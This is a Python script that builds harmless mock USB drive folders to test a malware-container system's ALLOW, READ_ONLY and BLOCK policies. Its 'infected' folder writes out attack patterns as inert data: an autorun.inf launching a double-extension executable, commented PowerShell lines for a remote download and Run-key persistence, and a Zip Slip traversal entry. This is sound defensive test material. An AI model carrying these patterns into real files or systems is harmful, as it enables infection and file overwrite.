"""Generate harmless mock USB drive folders for testing the USB Malware Container System.

NONE of these files are real malware. They contain only benign text, inert
header markers, or harmless test comments so all three policy decisions
(ALLOW / READ_ONLY / BLOCK) can be demonstrated safely.
"""

from __future__ import annotations

import zipfile
from pathlib import Path

from usb_container import config


def generate_demo_usbs(base_dir: Path = config.DEMO_USB_DIR) -> dict[str, str]:
    base_dir.mkdir(parents=True, exist_ok=True)

    # 1. Clean USB drive -> expected policy: ALLOW
    clean_dir = base_dir / "clean_drive"
    clean_dir.mkdir(parents=True, exist_ok=True)
    (clean_dir / "notes.txt").write_text(
        "Project meeting notes.\nAgenda:\n- Review dashboard layout\n- Prepare final slides\n",
        encoding="utf-8",
    )
    (clean_dir / "budget.csv").write_text(
        "item,cost\nUSB Flash Drive,15\nNotebook,5\nCables,10\n",
        encoding="utf-8",
    )
    (clean_dir / "readme.md").write_text(
        "# Clean Demo USB\nOnly safe text and CSV documents are stored on this drive.\n",
        encoding="utf-8",
    )

    # 2. Suspicious USB drive -> expected policy: READ_ONLY
    susp_dir = base_dir / "suspicious_drive"
    susp_dir.mkdir(parents=True, exist_ok=True)
    (susp_dir / "quarterly_report.txt").write_text(
        "Benign report text.\nStatus: On track for Q4 delivery.\n",
        encoding="utf-8",
    )
    (susp_dir / "helper_script.py").write_text(
        "# HARMLESS TEST SCRIPT (never executed by the container)\n"
        "import subprocess\n"
        "import urllib.request\n"
        "def preview():\n"
        "    return 'This is only a static AST test marker.'\n",
        encoding="utf-8",
    )
    (susp_dir / "system_check.bat").write_text(
        "@echo off\n"
        "REM Harmless test batch file containing benign recon keyword markers\n"
        "whoami\n"
        "echo Done.\n",
        encoding="utf-8",
    )

    # 3. High-risk / Simulated Infected USB drive -> expected policy: BLOCK
    infected_dir = base_dir / "infected_drive"
    infected_dir.mkdir(parents=True, exist_ok=True)
    (infected_dir / "photos_readme.txt").write_text(
        "Safe decoy document alongside simulated threat markers.\n",
        encoding="utf-8",
    )
    # Inert autorun.inf test file
    (infected_dir / "autorun.inf").write_text(
        "[AutoRun]\n"
        "open=invoice.pdf.exe\n"
        "action=Open Shared Photos\n"
        "label=Simulated Infected USB\n",
        encoding="utf-8",
    )
    # Inert disguised executable marker (double extension + MZ header bytes only, NOT a runnable binary)
    (infected_dir / "invoice.pdf.exe").write_bytes(
        b"MZ"
        + b"\x00" * 58
        + b"\x40\x00\x00\x00"
        + b"PE\x00\x00"
        + b"\x64\x86\x03\x00"
        + b"\x00" * 16
        + b"USB_MALWARE_TEST_MARKER\n"
        + b"This is a harmless, non-executable test artifact.\n"
    )
    # Inert test file containing static detection markers only (never executed)
    (infected_dir / "updater.ps1").write_text(
        "# HARMLESS SIMULATION MARKER - NOT REAL MALWARE\n"
        "# powershell -EncodedCommand DUMMY_TEST\n"
        "# Invoke-WebRequest http://example.invalid/test.bin\n"
        "# reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Test\n",
        encoding="utf-8",
    )
    # Inert mock ZIP archive containing a harmless traversal entry + embedded macro marker
    mock_zip_path = infected_dir / "project_docs.docx"
    with zipfile.ZipFile(mock_zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("word/document.xml", "<doc>Harmless mock OOXML test document.</doc>")
        zf.writestr("word/vbaProject.bin", "HARMLESS_MACRO_PLACEHOLDER")
        zf.writestr("../escape_test.txt", "Harmless Zip Slip test marker.")

    return {
        "clean_drive": str(clean_dir),
        "suspicious_drive": str(susp_dir),
        "infected_drive": str(infected_dir),
    }


if __name__ == "__main__":
    paths = generate_demo_usbs()
    print("Generated harmless demo USB folders:")
    for name, path in paths.items():
        print(f"  - {name}: {path}")
